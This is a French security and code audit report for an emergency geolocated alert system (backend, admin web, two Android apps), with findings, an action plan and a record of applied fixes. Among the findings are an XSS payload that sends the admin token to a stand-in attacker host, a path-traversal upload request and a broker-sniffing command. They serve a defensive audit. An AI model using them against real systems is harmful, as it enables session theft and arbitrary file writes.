# 📋 RAPPORT D'AUDIT TECHNIQUE

**Système audité :** Alerte Géo / Lushisure (alerte géolocalisée d'urgence, RD Congo)
**Date :** 2026-10-25
**Objectif de l'audit :** préparer un **déploiement réel** (le prototype de mémoire est terminé).
**Périmètre :** trois dépôts, lus intégralement.

| Repère | Dépôt | Contenu |
|---|---|---|
| **[B]** | `~/Documents/Memoire` | Backend Node/Express + PostGIS + MQTT, espace admin (`admin-web/`), portail organisation (`organisation-web/`), Docker Compose |
| **[C]** | `~/StudioProjects/citoyenne` | App Android citoyen (Kotlin, Views) |
| **[S]** | `~/AndroidStudioProjects/secouriste` | App Android secouriste (Kotlin, Views) |

Les chemins sont donnés relativement à la racine de chaque dépôt, préfixés du repère.
Chaque constat critique a été **vérifié** (lecture du code, exécution d'une preuve ou
requête en lecture seule sur la base de dev). Ceux qui restent à confirmer sur un
appareil réel sont marqués « à vérifier ».

---

## 1. Vue d'Ensemble & Architecture

### Stack détectée

- **Backend [B]** : Node 20, Express 5.2, `pg-promise` (PostgreSQL 16 + PostGIS 3.4),
  client `mqtt` 5, `jsonwebtoken`, `bcryptjs`, `multer` (uploads), `helmet`,
  `express-validator`. Architecture en couches **routes → services → SQL paramétré**.
  Docker Compose : `postgres`, `mosquitto` (Eclipse Mosquitto 2), `backend`. Une boucle
  `setInterval` (10 s) fait expirer les propositions sans réponse.
- **Web [B]** : deux pages HTML uniques sans build (`admin-web/index.html`,
  `organisation-web/index.html`), vanilla JS, Leaflet et Chart.js via CDN, JWT stocké
  dans `localStorage`.
- **Apps Android [C] et [S]** : Kotlin, View Binding, Navigation, Retrofit 2.11 + Gson,
  Paho `MqttAsyncClient` en singleton, `EncryptedSharedPreferences`, osmdroid (tuiles
  OpenStreetMap), Play Services Location. L'API et le broker se configurent dans
  `local.properties` via des champs `BuildConfig`. L'app [S] a un service de premier plan
  (`InterventionService`) qui maintient MQTT et le GPS actifs.

### Flux principal

```
Citoyen [C] --POST /alertes (HTTP)--> Backend [B] --dispatch PostGIS--> proposition
   ^                                     |                                   |
   |  MQTT notifications/citoyen/{id}    |  MQTT notifications/secouriste/{id}
   +-------------------------------------+---------------------> Secouriste [S]
                                              accepter/décliner (HTTP), statut, GPS (HTTP)
```

### Points forts

- Le découpage est propre et constant d'un dépôt à l'autre, avec un vocabulaire
  métier en français et des commentaires qui expliquent le **pourquoi**.
- **Aucune injection SQL trouvée** : toutes les requêtes sont paramétrées (`$1`, `$2`).
- Le cycle de vie est bien pensé : propositions avec expiration et relance, détection
  des doublons géographiques, suspension vérifiée en base à chaque requête
  (`[B] src/middleware/auth.js:33-39`), arrêt propre et `/health` réel.
- Pour la résilience mobile, le choix d'une session MQTT persistante avec `clientId`
  stable et QoS 1 est bon. La reprise passe aussi par `mes-alertes` et `mes-propositions`.
- Le backend est bien testé : **139 tests**, 138 verts, **80 % des lignes couvertes**.

### Note globale de santé : **D** (non déployable en l'état)

| Composant | Note | Résumé |
|---|---|---|
| Backend + web [B] | **D** | Code propre et testé, mais plusieurs failles exploitables (XSS admin, écriture de fichier arbitraire, autorisations cassées) et une infra « dev » (broker anonyme, secrets en dur) |
| App citoyen [C] | **C** | Bonne structure (ViewModels, tests), mais transport en clair, journaux sensibles, 3 tests cassés |
| App secouriste [S] | **D** | Fonctionnelle mais sans aucun test, logique dans les écrans, plantage probable sur Android 14+, gestion de disponibilité fragile |

Une fois les failles de sécurité corrigées, la **qualité du code** seule vaudrait
environ **B-**. La note D traduit la distance qui reste avant une **mise en production**
où des vies et des positions réelles sont en jeu.

---

## 2. Alertes Critiques (Bloquants / Sécurité)

> À corriger **avant tout** déploiement, même un pilote. Classées par gravité.

### C1. Broker MQTT ouvert à tous : n'importe qui peut lire les positions et les alertes en direct

- `[B] docker/mosquitto/mosquitto.conf:1-3` contient `allow_anonymous true`, n'a
  **aucune ACL** et a `persistence false`.
- `[B] docker-compose.yml:27-28` expose le port `1883` sur toutes les interfaces.
- **Conséquence :** un simple `mosquitto_sub -t '#'` suffit pour recevoir en clair les
  positions GPS des secouristes 24 h/24 (`secouristes/position/*`, publiées même hors
  intervention, `[B] src/routes/secouristes.js:78-82`). La même commande donne les alertes
  avec la position du citoyen (`alertes/nouvelle/*`), ainsi que les nom, prénom et position
  envoyés aux proches (`proches/alerte/*`). N'importe qui peut aussi **publier** de
  fausses notifications.
- **Problème aggravant :** avec `persistence false`, un redémarrage du broker efface les
  sessions persistantes et les messages QoS 1 en file d'attente. Cela annule la garantie
  de livraison démontrée dans le mémoire.

### C2. XSS stockée dans l'espace admin, exploitable sans compte, qui permet de voler la session admin

- `[B] admin-web/index.html` injecte des données saisies par les utilisateurs dans
  `innerHTML` **sans échappement** :
  - `:1114` et `:1129` : nom du citoyen, liste des alertes ;
  - `:1197` et `:1210` : nom et email de l'organisation ;
  - `:1354` et `:1369` : nom de l'utilisateur ;
  - `:1295` : nom original d'une pièce jointe.
- Les points d'entrée ne filtrent pas : `[B] src/routes/auth.js:10-11` (inscription
  citoyen) et `[B] src/routes/organisations.js:30` (inscription d'organisation,
  **publique**).
- **Scénario :** une organisation s'inscrit avec le nom
  `<img src=x onerror="fetch('//attaquant/?t='+localStorage.ag_token)">`. Quand l'admin
  ouvre l'onglet Organisations, son JWT (stocké dans `localStorage`, `:818`, valable 7 j)
  part chez l'attaquant. Celui-ci peut alors valider de fausses organisations, puis de
  faux secouristes qui recevront les positions des citoyens.
- Le portail organisation, lui, échappe correctement les données
  (`[B] organisation-web/index.html:568`, fonction `esc`). Il suffit de reprendre ce modèle.

### C3. Upload du rapport : traversée de chemin, donc écriture de fichier arbitraire sur le serveur ✅ preuve exécutée

- `[B] src/config/upload.js:50-53` construit le nom du fichier avec `req.params.id` brut.
  Express décode `%2F`, et `multer` fait un `path.join`.
- `[B] src/routes/alertes.js:257-262` lance multer **avant** la validation `isUUID()` et
  avant le contrôle d'assignation (`alerteDuSecouriste`, `:271`).
- **Preuve exécutée** (conteneur jetable, mêmes versions de `express` et `multer`) :
  `POST /api/alertes/..%2F..%2Fevil/rapport` écrit `evil_<ts>.js` **deux dossiers
  au-dessus** du dossier `rapports`. En production (`UPLOAD_DIR=/app/uploads`), cela
  permet d'écrire dans `/app/src/...`, avec une extension choisie par l'attaquant.
  Il suffit d'un compte secouriste. Le fichier est écrit même si la requête finit en 403.

### C4. N'importe quel secouriste peut modifier, clôturer, annuler ou détourner n'importe quelle alerte

- `[B] src/routes/alertes.js:167-189` vérifie seulement le **rôle**.
  `[B] src/services/alerteService.js:418-480` ne vérifie **ni l'assignation, ni la
  transition**.
- Pire : `statut='en_cours'` **réassigne** l'alerte à l'appelant (`alerteService.js:453-465`).
  Un secouriste peut donc voler une intervention déjà acceptée par un collègue, ou
  rouvrir une alerte `cloture` ou `annulee`.
- Aucun test ne couvre ce cas : `[B] tests/integration/alertes.test.js` vérifie
  seulement le rôle citoyen (`:426`).

### C5. Fuites de données personnelles par l'API

- `GET /api/alertes/:id` (`[B] src/routes/alertes.js:151-164`) est ouvert à **tout compte
  authentifié**, citoyens compris. Il renvoie le nom, le téléphone, la position et le
  rapport d'intervention de n'importe quelle alerte.
- `GET /api/alertes` (`:76-93`) donne à **chaque secouriste** toutes les alertes de
  toutes les organisations, avec l'identité et le téléphone des citoyens.
- La recherche de proches (`[B] src/services/procheService.js:182-198`) renvoie l'**email
  et le téléphone** de n'importe quel citoyen. Les jokers `%` et `_` ne sont pas échappés :
  `q=%%` liste tout le monde, 20 par 20. On peut donc aspirer tout l'annuaire.

### C6. Secrets en dur et services d'infrastructure exposés

- `[B] docker-compose.yml:8` et `:49` : mot de passe Postgres `"1234"`. Le port `5432`
  est publié sur l'hôte (`:10-11`).
- `:53` : `JWT_SECRET` **versionné dans git**. Quiconque a lu le dépôt peut forger un
  token admin.
- `:42` : `NODE_ENV: development`.
- `[B] src/config/database.js:13` : mot de passe par défaut `'1234'` en repli silencieux.
- `[B] src/config/init-db.js:7` : comptes de démo (`admin@alerte.cd`, etc.) avec le mot
  de passe `password123`.

### C7. Tout le trafic applicatif est en clair, et les apps journalisent les mots de passe et les JWT

- La base d'URL est codée en dur en `http://` : `[C] .../data/network/ApiClient.kt:16`
  et `[S] .../data/network/ApiClient.kt:13`. Le trafic clair est autorisé :
  `[C] app/src/main/AndroidManifest.xml:23` et `[S] app/src/main/AndroidManifest.xml:36`.
  Le backend n'a pas de terminaison TLS.
- `HttpLoggingInterceptor.Level.BODY` est **actif en release** : `[C] ApiClient.kt:29-31`
  et `[S] ApiClient.kt:26-28`. Le mot de passe du login et chaque `Authorization: Bearer`
  partent dans logcat.
- Sur un réseau mobile ou un Wi-Fi public, les identifiants et les positions passent
  en clair.

### C8. Une alerte sans secouriste disponible reste « en attente » indéfiniment, sans que personne le sache

- Quand il n'y a aucun candidat, ou que tous ont décliné, le backend publie sur
  `alertes/generale` (`[B] src/services/alerteService.js:193-197` et `:359-362`). **Aucun
  client n'est abonné à ce topic.**
- Le citoyen voit « en attente de prise en charge » sans limite de temps. Aucune
  organisation et aucun admin n'est prévenu. L'alerte n'est pas relancée quand un
  secouriste repasse en service.
- Le dispatch n'a **pas de rayon maximal** : à l'échelle du pays, le « plus proche »
  peut se trouver dans une autre ville.
- Pour un système d'urgence, c'est un **risque pour la sécurité des personnes**, pas
  seulement un bug.

---

## 3. Analyse Détaillée par Axe

### 3.1 Qualité du code & Antipatterns

**Ce qui va bien**

- Le code est lisible et uniforme : nommage français cohérent, fonctions courtes côté
  services, commentaires qui expliquent les choix (ex. `clientId` stable, garde-fou
  « anti-retour » du statut dans `[C] ui/alerte/AlerteFragment.kt:53-79`).
- La lecture de `errorBody()` est bien appliquée dans [C] (`AuthRepository`,
  `AlerteRepository`, `ProcheRepository`).
- [C] utilise des ViewModels pour les écrans principaux. La rotation est correctement
  gérée et le binding est libéré dans `onDestroyView`.

**Ce qui ne va pas**

- **Duplication entre les deux apps** : `ApiClient`, `MqttManager`, `TokenManager`,
  `SessionManager`, `NetworkError` et `AuthResult` sont copiés-collés entre [C] et [S].
  Ils divergent déjà : compileSdk 35 contre 36, `paho.android.service` présent dans [C]
  seulement.
- **Code de mesure du mémoire resté en production** : `Log.i("MesureTestC", ...)` dans
  `[C] data/repository/AlerteRepository.kt:31` et `:46`, et dans
  `[S] data/network/MqttManager.kt:76`. Dans [C], ce code **casse 3 tests unitaires** (voir 3.4).
- **[S] ne respecte pas la convention `errorBody()`** : `SecouristeRepository.kt:30,40,47,58,67,74,80,89,99,108`
  lit `r.body()?.message`, qui vaut `null` sur une réponse 4xx. Les messages serveur
  (403 « non assignée », 409…) sont donc remplacés par un texte générique.
- **[S] n'a aucun ViewModel** : la logique métier vit dans `DetailInterventionActivity`
  (409 lignes) et `InterventionsFragment`. Repositories, `TokenManager` et Retrofit sont
  recréés dans **chaque** écran, avec un `ApiClient.retrofit.create(...)` répété partout.
- **[B] mélange SQL et routes** : de gros blocs SQL sont écrits directement dans
  `src/routes/alertes.js:102-142`, `secouristes.js:107-258` et `organisations.js:132-158`,
  ce qui contourne la couche service. La fonction `validate()` est dupliquée dans
  7 fichiers de routes.
- **Restes inutilisés** :
  - [C] : plugin Compose, `material3` Compose et le dossier `ui/theme/*.kt` (aucune
    référence, `[C] app/build.gradle.kts:5,69,89`) ;
  - [C] : `paho.android.service:1.1.1` inutilisé (`:104`) et permission
    `WRITE_EXTERNAL_STORAGE` inutile (`AndroidManifest.xml:11-12`) ;
  - [C] et [S] : entrées Compose mortes dans `gradle/libs.versions.toml` ;
  - [C] : commentaire « ← ton package exact » (`MainActivity.kt:1`).
- **Statuts en chaînes brutes** partout dans Kotlin (`"en_cours"`, `"cloture"`…), au
  lieu d'une `enum`. Une faute de frappe passe sans erreur à la compilation.
- **Libellés codés en dur** dans le Kotlin de [S], sans accents (« Cloturer »,
  « definitive », « etatique ») : l'interface n'est pas homogène et pas traduisible.
- `notifyDataSetChanged()` sur les listes (`[S] ui/InterventionAdapter.kt:23`,
  `HistoriqueAdapter.kt:22`) au lieu de `ListAdapter` + `DiffUtil`.

### 3.2 Robustesse & Performance

**Concurrence et cohérence des données [B]**

- **Aucune transaction** dans `creerAlerte`, `repondreAttribution` et `mettreAJourStatut`.
  Ils enchaînent plusieurs `UPDATE` indépendants (`alerteService.js:287-399`, `:614-632`,
  `:452-507`).
- **Double attribution possible** : `repondreAttribution` lit la tentative puis la passe
  à `acceptee` **sans garde** `AND statut='proposee'` (`:626-629`). Si `expirerPropositions`
  (`:211-247`) l'expire et relance vers B au même moment, A et B croient tous deux avoir
  l'intervention. La fenêtre de risque se situe au 45e seconde.
- **Résurrection d'une alerte annulée** : `annulerParCitoyen` (`:741-744`) ne clôt pas les
  tentatives `proposee`. Le secouriste proposé peut encore accepter (pas de contrôle
  `a.statut='en_attente'`, `:604-632`), puis son app appelle `en_cours`, ce qui rouvre
  l'alerte. Le secouriste n'est d'ailleurs **pas prévenu** de l'annulation :
  `secouriste_id` est encore `NULL` au stade de la proposition, donc `:748` ne publie rien.
- **« Une seule alerte active »** est vérifiée par lecture puis insertion (`:272-297`) :
  deux requêtes simultanées créent deux alertes. Le maintien prolongé du SOS limite le
  risque sans le supprimer.

**Bugs fonctionnels confirmés [B]**

- **La durée d'intervention n'est jamais calculée** : `mettreAJourStatut` utilise
  `alerte.prise_en_charge_at` (`:553`), mais cette colonne **n'est pas dans le SELECT**
  (`:432-441`), donc `duree_intervention` vaut toujours `NULL`. En base de dev,
  **44 incidents sur 84** pris en charge n'ont pas de durée. Les 40 qui en ont une
  semblent venir des données injectées. L'analyse spatiale du mémoire est faussée sur
  ce point.
- **La table `notifications` grossit sans limite** : chaque alerte insère une ligne pour
  **chaque** secouriste en service (`:390-399`), avec un contenu générique jamais relu.
  La base de dev en contient **1 320 045 lignes**, héritées des tests de charge.

**Performance [B]**

- La stratégie de dispatch par défaut est `node` (`alerteService.js:8`,
  `docker-compose.yml:52`). Elle charge **tous** les secouristes et calcule en O(n).
  Vos propres mesures (`load-tests/RESULTATS.md:79-87`) montrent que `sql` (KNN + GIST)
  reste stable à ~3,3 ms, contre 16,7 ms pour `node` à 500 secouristes. `sql` doit
  devenir la valeur par défaut.
- Index manquants : `alertes(citoyen_id)`, `alertes(secouriste_id)` (clés étrangères
  très filtrées) et `tentatives_attribution(statut, created_at)` (parcourue toutes les 10 s).
  La recherche `ILIKE '%x%'` sur 5 colonnes fait un parcours complet de table
  (`pg_trgm` à prévoir).
- Au-delà d'une instance, ça casse : la boucle `setInterval` (`server.js:98-102`) et le
  `clientId` MQTT fixe `backend-server` (`docker-compose.yml:67`) ne supportent pas deux
  backends en parallèle. Une seule instance est acceptable pour un pilote, mais il faut
  le savoir.

**Robustesse mobile ([C], [S]) dans le contexte congolais**

- **Un seul canal de notification (MQTT)** : si Android tue le processus, le secouriste
  ne reçoit plus rien. C'est fréquent sur les Tecno, Infinix et itel très répandus en
  RDC, qui ont des optimisations de batterie agressives. Ni push FCM en secours, ni
  repli par SMS pour le citoyen quand il n'y a pas de données.
- **[C] SOS bloqué tant qu'il n'y a pas de premier fix GPS** : `GpsState.Searching`
  désactive le bouton (`AlerteFragment.kt:146-153`), et aucun repli sur `lastLocation`
  n'est prévu (`:401-422`). En intérieur, l'appel au secours peut rester impossible
  plusieurs minutes. Il n'y a pas non plus de solution hors ligne (SMS, numéro
  d'urgence à appeler).
- **[S] Disponibilité incohérente** :
  - la déconnexion n'envoie pas `hors_service` (`MainActivity.kt:107-114`), donc le
    backend continue à proposer des alertes à un compte déconnecté (45 s perdues à chaque fois) ;
  - chaque nouveau lancement **force** `en_service` (`:77-80`), même si le secouriste
    s'était mis hors service.
- **[S] Batterie et forfait data** : GPS en `PRIORITY_HIGH_ACCURACY` toutes les 5 à 8 s,
  et un `PATCH /position` HTTP à chaque point (`InterventionService.kt:97-103`), **même
  sans intervention en cours**. Les données mobiles sont chères en RDC.
- **[S] Plantage probable sur Android 14+ (à vérifier)** : `InterventionService` démarre
  un service de premier plan de type `location` avant que la permission soit accordée
  (`MainActivity.kt:84-94`). Le repli `startForeground(id, notif)`
  (`InterventionService.kt:85-88`) reprend le type déclaré dans le manifeste et risque
  de relever la même `SecurityException`, non rattrapée cette fois.
- **Événements MQTT perdus** : `_notification` est un `MutableLiveData` à un seul
  emplacement (`[C] MqttManager.kt:48`, `[S] MqttManager.kt:39`). Deux messages proches
  (ex. `nouvelle_alerte` puis `proposition_expiree`) sont fusionnés par `postValue`.
- Petits défauts [S] :
  - dans la feuille de rapport, le bouton reste désactivé après une erreur
    (`DetailInterventionActivity.kt:343-346`, `:357-359`) ;
  - `requireContext()` est appelé après le détachement du fragment
    (`InterventionsFragment.kt:243`) ;
  - le mot de passe est passé dans `.trim()` (`LoginActivity.kt:39`, et `[C]
    LoginActivity.kt:43`).
- **Carte** : les tuiles viennent directement de `tile.openstreetmap.org` (MAPNIK). Leur
  politique d'usage interdit un trafic applicatif important. Il faudra un fournisseur
  ou un cache de tuiles.
- `allowBackup="true"` combiné à `EncryptedSharedPreferences` : une restauration de
  sauvegarde rend les préférences illisibles, car la clé Keystore n'est pas restaurée.
  C'est un plantage connu. Par ailleurs, `security-crypto:1.1.0-alpha06` est déprécié.

### 3.3 Sécurité

En plus des alertes critiques C1 à C8 :

- **Aucune limitation de débit** sur `/auth/login` (force brute), `/auth/register` et
  `/organisations/register` (spam de comptes), ni sur `POST /alertes`.
- **Le gestionnaire d'erreurs renvoie `err.message` brut** pour les erreurs 500
  (`[B] src/server.js:72-78`) : les messages SQL et internes partent chez le client.
- **CORS ouvert à toutes les origines** (`server.js:20`).
- **Dépendances vulnérables** (`npm audit --omit=dev`) : **6 vulnérabilités** (1 critique,
  4 hautes, 1 modérée). Elles concernent `proxy-addr` (critique, à surveiller derrière un
  reverse proxy), `multer ≤ 2.4.0` (DoS), `body-parser`, `ws`, `ip-address` et `qs`.
  Toutes se corrigent avec `npm audit fix`.
- **Image Docker** (`[B] alerte-geo/backend/Dockerfile`) : tourne en `root`. La ligne
  `npm ci || npm install` (`:6`) masque un lockfile désynchronisé.
- **Web** : l'URL de l'API est codée en dur (`admin-web/index.html:813`,
  `organisation-web/index.html:290`), le JWT est dans `localStorage` (ce qui aggrave C2),
  et les scripts CDN n'ont pas d'attribut `integrity` (SRI) (`admin-web/index.html:806-808`).
- **Android** :
  - `[C] MainActivity` est `exported="true"` sans raison (`AndroidManifest.xml:29`) ;
  - les identifiants MQTT sont dans `BuildConfig`, donc récupérables dans l'APK, et
    partagés par tous les utilisateurs ;
  - `isMinifyEnabled = false` en release dans [C] et [S], sans configuration de signature.
- **Données personnelles** : positions GPS, téléphones et rapports médicaux ne sont ni
  purgés ni anonymisés (aucune durée de conservation). Le cadre légal congolais sur les
  données personnelles est à vérifier avec un juriste avant le pilote.

**Ce qui est déjà bien fait :** bcrypt, JWT avec vérification de `actif` en base à chaque
requête, `helmet`, validation systématique des entrées, SQL paramétré, scoping strict
des routes organisation (`getSecouristeScoppe`, 404 hors périmètre), upload des pièces
d'organisation nommées par un id serveur.

### 3.4 Testabilité & Maintenabilité

| Dépôt | Tests | Résultat (exécutés le 2026-10-25) | Couverture |
|---|---|---|---|
| [B] | 139 (jest + supertest, base de test dédiée) | **138 ✓ / 1 ✗** (upload de pièce : environnemental, dossier `uploads/` appartenant à root, déjà documenté) | lignes 80 %, branches 67 % |
| [C] | 42 unitaires + 5 instrumentés | **39 ✓ / 3 ✗** dans `AlerteRepositoryTest` | non mesurée |
| [S] | 2 tests d'exemple | aucun test réel | 0 % |

- **Cause des 3 échecs [C] (identifiée) :** `android.util.Log.i("MesureTestC", ...)`
  dans `AlerteRepository.creerAlerte` (`:31`). En test JVM, `Log` n'est pas simulé et
  lève une exception, que le `catch` transforme en « erreur inattendue ». Supprimer
  ces journaux de mesure suffit à remettre les 3 tests au vert.
- **Trous de couverture [B]** : aucun test d'autorisation croisée (secouriste B sur
  l'alerte de A, citoyen sur `GET /alertes/:id`), aucun test de concurrence
  (accepter/expirer), aucun test de traversée de chemin à l'upload. Ce sont précisément
  les failles C3, C4 et C5.
- **Pas d'intégration continue** dans aucun des trois dépôts : les tests ne tournent
  que s'il y pense.
- **Migrations manuelles** (`src/config/migrations/001…009`) sans table de suivi : on ne
  sait pas quelle base est à quel niveau. `init-db.js` est destructif.
- **Configuration** :
  - `.env.example` est incomplet : il manque `MQTT_PROTOCOL`, `MQTT_USERNAME`,
    `MQTT_PASSWORD`, `RAYON_DOUBLON_M`, `DELAI_PROPOSITION_S` et `DEMO_PASSWORD` ;
  - il n'y a pas de configuration release Android (signature, URL de production) ;
  - `versionCode = 1` dans les deux apps.
- **Exploitation** : pas de sauvegarde de la base, pas de remontée des plantages des
  apps, journaux en `console.*` non structurés.
- **Documentation** : [S] n'a ni notes de développement ni `README`. Les notes de
  développement de [C] citent encore « 82 tests » côté backend, alors qu'il y en a 139.

---

## 4. Plan d'Action Priorisé

### Étape 1 : Quick wins (impact fort / effort faible)

Ordre conseillé : d'abord ce qui ferme une faille exploitable, puis la fiabilité,
puis le ménage. Chaque point tient en moins d'une demi-journée.

| # | Action | Dépôt / fichier | Corrige |
|---|---|---|---|
| 1 | Échapper toutes les données injectées dans `innerHTML` (reprendre `esc()` du portail organisation) | [B] `admin-web/index.html` | C2 |
| 2 | Upload du rapport : valider l'UUID et l'assignation **avant** multer, et construire le nom avec `path.basename` + un id serveur | [B] `src/routes/alertes.js:253-263`, `src/config/upload.js:50-53` | C3 |
| 3 | `mettreAJourStatut` : exiger que l'alerte soit assignée à l'appelant, supprimer la réassignation sur `en_cours`, autoriser seulement les transitions valides (`en_cours→en_route→sur_place→cloture`, annulation avant clôture) | [B] `src/services/alerteService.js:418-480` | C4 |
| 4 | `GET /alertes/:id` réservé au citoyen auteur, au secouriste assigné ou proposé et à l'admin ; `GET /alertes` réservé à l'admin | [B] `src/routes/alertes.js:76-164` | C5 |
| 5 | Recherche de proches : ne plus renvoyer email et téléphone, échapper `%` et `_`, ou passer à une correspondance exacte sur email ou téléphone | [B] `src/services/procheService.js:182-198` | C5 |
| 6 | Mosquitto : `allow_anonymous false` + fichier de mots de passe (backend, apps), `persistence true`, port 1883 non publié sur Internet. Première étape avant les ACL par utilisateur (Étape 2) | [B] `docker/mosquitto/mosquitto.conf`, `docker-compose.yml:27-28` | C1 (partiel) |
| 7 | Secrets dans `.env` non versionné, nouveau `JWT_SECRET` aléatoire (l'actuel est grillé), ne plus publier 5432, `NODE_ENV=production`, retrait du repli `'1234'`, pas de comptes de démo en production | [B] `docker-compose.yml`, `src/config/database.js:13`, `src/config/init-db.js` | C6 |
| 8 | Journaux HTTP : `Level.NONE` hors `BuildConfig.DEBUG` ; supprimer les journaux `MesureTestC` (remet 3 tests [C] au vert) | [C] `ApiClient.kt:29-31`, `AlerteRepository.kt:31,46` ; [S] `ApiClient.kt:26-28`, `MqttManager.kt:76` | C7 (partiel), tests |
| 9 | Gestionnaire d'erreurs : message générique sur les 500, détail seulement dans les journaux | [B] `src/server.js:72-78` | fuite d'infos |
| 10 | `express-rate-limit` sur login, register, register organisation et création d'alerte | [B] `src/server.js` + routes | force brute, spam |
| 11 | `npm audit fix`, puis relancer la suite de tests | [B] `alerte-geo/backend` | 6 vulnérabilités |
| 12 | `STRATEGIE_RECHERCHE=sql` par défaut | [B] `alerteService.js:8`, `docker-compose.yml:52` | performance |
| 13 | Ajouter `a.prise_en_charge_at` au SELECT de `mettreAJourStatut` | [B] `alerteService.js:432-441` | durée toujours NULL |
| 14 | Supprimer l'insertion d'une notification par secouriste à chaque alerte | [B] `alerteService.js:390-399` | 1,3 M lignes inutiles |
| 15 | Garde `AND statut='proposee'` sur l'acceptation, contrôle `alerte.statut='en_attente'`, et clôture des tentatives à l'annulation citoyen avec notification au secouriste proposé | [B] `alerteService.js:604-632`, `:741-750` | doubles attributions, alerte ressuscitée |
| 16 | [S] : envoyer `hors_service` à la déconnexion, ne plus forcer `en_service` au lancement | [S] `MainActivity.kt:77-80`, `:107-114` | dispatch vers des absents |
| 17 | [C] : `MainActivity` en `exported="false"`, retirer `paho.android.service`, Compose et `WRITE_EXTERNAL_STORAGE` | [C] `AndroidManifest.xml`, `app/build.gradle.kts` | surface d'attaque, poids de l'APK |
| 18 | Index `alertes(citoyen_id)`, `alertes(secouriste_id)`, `tentatives_attribution(statut, created_at)` (nouvelle migration `010`) | [B] `src/config/migrations/` | performance |
| 19 | Tests de non-régression pour 2 à 5 (autorisation croisée, traversée de chemin, accès au détail d'alerte) | [B] `tests/integration/` | verrouille C3, C4, C5 |

### Étape 2 : Chantiers de refactorisation (moyen / long terme)

Ordre conseillé pour un **pilote dans une ville** (Lubumbashi ?), puis pour une montée
en charge.

1. **HTTPS de bout en bout** (prérequis du pilote). Reverse proxy (Caddy ou Nginx +
   Let's Encrypt) devant l'API et les pages web. Retirer `usesCleartextTraffic`, passer
   l'URL en `https://` par type de build et ajouter un `network_security_config`. MQTT
   en TLS (8883). Corrige complètement C7.
2. **MQTT authentifié par utilisateur avec ACL**. Chaque client ne lit que ses propres
   topics (`notifications/citoyen/%u`…). Les identifiants sont délivrés par le backend
   (plugin d'authentification qui valide le JWT, ou *dynamic security* de Mosquitto) au
   lieu d'un compte partagé dans l'APK. Ne publier `secouristes/position/*` que pendant
   une intervention, et seulement au citoyen concerné. Corrige complètement C1.
3. **Cycle de vie des alertes transactionnel**. Machine à états explicite en base
   (transitions autorisées), `db.tx` + `SELECT … FOR UPDATE` sur l'alerte et ses
   tentatives, publications MQTT **après** validation de la transaction. Tests de
   concurrence.
4. **Escalade quand personne ne répond** (C8). Rayon maximal de dispatch par domaine,
   message clair au citoyen avec les numéros d'urgence locaux, alerte au tableau de bord
   de l'organisation et de l'admin, re-dispatch automatique quand un secouriste repasse
   en service, délai maximal avant escalade.
5. **Notifications résilientes**. Push FCM en canal de secours pour le secouriste (réveil
   même si le processus est tué), guide de désactivation des optimisations de batterie
   pour les marques courantes en RDC, et **repli SMS** pour le SOS citoyen sans données
   (passerelle SMS d'un opérateur local, ou envoi d'un SMS formaté vers un numéro
   central). Dans [C], repli sur `lastLocation` pour ne jamais bloquer le SOS.
6. **Remettre l'app secouriste à niveau**. ViewModels + tests (au moins
   `SecouristeRepository` et la logique de propositions), lecture de `errorBody()`,
   correction du service de premier plan sur Android 14+ (démarrer seulement une fois la
   permission accordée, et tester sur un appareil réel), GPS adaptatif (haute précision
   seulement pendant une intervention, envoi groupé), `ListAdapter`/`DiffUtil`, statuts
   en `enum`, libellés en `strings.xml`.
7. **Socle commun Android**. Extraire `ApiClient`, `MqttManager`, `TokenManager`,
   modèles et utilitaires dans un module partagé (ou au minimum un dépôt de référence),
   avec un catalogue de versions unique (`libs.versions.toml`) et une injection de
   dépendances légère (une seule instance de Retrofit et des repositories).
8. **Chaîne de livraison**. CI (GitHub Actions ou Gitea Actions) qui lance `jest`,
   `gradle test` et `lint` à chaque push. Signature release, R8 activé, `versionCode`
   automatique, remontée des plantages et canal de distribution (Play Store, ou APK
   signé pour le pilote).
9. **Exploitation du serveur**. Sauvegardes PostgreSQL automatiques **hors serveur**,
   outil de migrations versionnées (`node-pg-migrate` ou équivalent), journaux
   structurés, supervision de `/health`, image Docker non-root, volume `uploads`
   sauvegardé, politique de conservation et purge des données personnelles.
10. **Dette du backend**. Sortir le SQL des routes vers les services, factoriser
    `validate()`, compléter `.env.example`, `pg_trgm` pour la recherche, préparer le
    multi-instance si besoin (verrou applicatif ou `pg_cron` pour l'expiration, `clientId`
    MQTT unique par instance).
11. **Cartographie**. Fournisseur de tuiles conforme (ou serveur de tuiles et cache
    hors ligne de la ville pilote), ce qui économise aussi la data des utilisateurs.

---

## 5. Suivi des correctifs

### Étape 1 : appliquée le 2026-10-25

Vérification : **backend 154/154 tests** (dont 15 nouveaux, contre
138/139 avant), **app citoyen 42/42** (contre 39/42), **app secouriste** compilée.
`npm audit --omit=dev` : **0 vulnérabilité** (contre 6). Stack de dev redémarrée et
contrôlée en direct : `/health` OK, MQTT anonyme refusé, login limité (429 au
11e essai).

| # | Statut | Ce qui a été fait (et écarts par rapport au plan) |
|---|---|---|
| 1 | ✅ | `esc()` sur toutes les données utilisateur de `admin-web` (listes, popups de carte, pièces, modales) |
| 2 | ✅ | UUID validé et assignation vérifiée **avant** multer ; nom de fichier 100 % serveur ; `basename` au téléchargement. Test : `..%2F..%2Fevil` → 400, rien écrit |
| 3 | ✅ | Secouriste assigné seul (sinon 403), transitions contrôlées (409), plus de réassignation sur `en_cours`, transaction + `FOR UPDATE` |
| 4 | ✅ | `GET /alertes` admin seul ; `GET /alertes/:id` réservé à l'auteur, au secouriste assigné ou proposé et à l'admin (404 sinon) |
| 5 | ✅ | Recherche sans email ni téléphone (`contact` masqué), email/téléphone en correspondance exacte, jokers échappés. **En plus** : invitation par `utilisateur_id`, et coordonnées d'un proche masquées tant que l'invitation n'est pas acceptée (sinon inviter quelqu'un suffisait à obtenir son téléphone). Apps adaptées |
| 6 | ✅ partiel | Anonyme refusé, persistance sur volume, comptes backend (publie) et applications (**lecture seule**, ni publication ni `#`). **Écart** : le port 1883 reste publié, car les téléphones s'y connectent directement ; `MQTT_BIND_IP=127.0.0.1` ou le pare-feu le ferment sur un serveur public. ACL par utilisateur et TLS : Étape 2 |
| 7 | ✅ | Secrets dans `.env` (non versionné) + `.env.example` ; compose bloquant si un secret manque ; Postgres sur `127.0.0.1` ; `NODE_ENV=production` ; plus de repli `'1234'` ; `init-db` refusé en production. **Base de dev** : mot de passe postgres changé, nouveau `JWT_SECRET` (tous les comptes doivent se reconnecter) |
